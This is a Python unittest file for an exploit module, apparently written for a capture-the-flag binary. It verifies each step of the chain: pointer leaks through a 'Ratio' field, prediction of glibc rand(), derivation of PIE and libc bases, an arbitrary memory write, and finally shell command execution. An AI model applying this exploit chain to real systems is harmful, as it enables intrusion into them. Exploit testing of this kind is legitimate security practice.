import ctypes
import struct
import unittest

import xpl


class ExploitTests(unittest.TestCase):
    def test_c_leak_preserves_newlines_inside_pointer_bytes(self):
        output = (b"\r\nC standard version: \xe1\x40\r\n\x88\xae\x7f\r\n"
                  b"\r\nLanguage: ASM\r\nRatio: 10 %\r\nArch: amd64\r\nYour choice: ")
        self.assertEqual(xpl.parse_c_version(output), b"\xe1\x40\n\x88\xae\x7f")

    def test_pointer_leak_reassembles_embedded_nul_bytes(self):
        base = 0x1000
        memory = b"\xe1\x40\x00\x00\x88\xae\x7f\x00"
        cli = xpl.Client.__new__(xpl.Client)
        cli.read_at = lambda addr: memory[addr-base:].split(b"\0", 1)[0]
        self.assertEqual(cli.read_pointer(base), 0xae88000040e1)

    def test_minion_moves_match_glibc(self):
        libc = ctypes.CDLL("libc.so.6")
        libc.srand(0x44444444 + 4444)
        expected = [(libc.rand() % 5 + 1) % 5 for _ in range(5)]
        self.assertEqual(xpl.minion_moves(1), expected)

    def test_pointer_as_decimal_double_preserves_all_bits(self):
        for addr in (0x7FFFFFFFDE28, 0x7F1234567890, 0x555555554043):
            encoded = xpl.pointer_double(addr)
            self.assertEqual(struct.unpack("<Q", struct.pack("<d", float(encoded)))[0], addr)

    def test_projects_unlock_and_ratio_discloses_stack_pointer(self):
        cli = xpl.Client(xpl.launch())
        try:
            for _ in range(100):
                cli.fight()
                if cli.projects == {"t", "w"}:
                    break
            self.assertEqual(cli.projects, {"t", "w"})
            leak = cli.show("t")
            self.assertRegex(leak, rb"Ratio: (?:[0-9]{14,}) %")
            addr = int(__import__("re").search(rb"Ratio: ([0-9]+) %", leak).group(1))
            self.assertIsInstance(cli.read_at(addr), bytes)
            pie, libc, ret = cli.derive_addresses(addr)
            self.assertEqual(pie, cli.p.libs()[str(xpl.BINARY.path)])
            self.assertEqual(libc, cli.p.libs()[str(xpl.LIBC.path)])
            self.assertEqual(cli.read_pointer(ret), pie + 0x40e1)
            scratch = pie + xpl.BINARY.bss() + 0x600 - xpl.BINARY.address
            cli.write_at(scratch, b"WRITE_PROOF_1234567!")
            self.assertEqual(cli.read_at(scratch), b"WRITE_PROOF_1234567!")
        finally:
            cli.p.close()

    def test_local_exploit_executes_command(self):
        cli = xpl.Client(xpl.launch())
        try:
            cli.exploit()
            cli.p.sendline(b"echo $((72000+49))")
            self.assertIn(b"72049", cli.p.recvuntil(b"72049", timeout=3))
        finally:
            cli.p.close()

    def test_cli_executes_command(self):
        cli = xpl.process(["python3", "xpl.py"])
        try:
            cli.sendline(b"echo $((61000+37))")
            self.assertIn(b"61037", cli.recvuntil(b"61037", timeout=25))
        finally:
            cli.close()


if __name__ == "__main__":
    unittest.main()
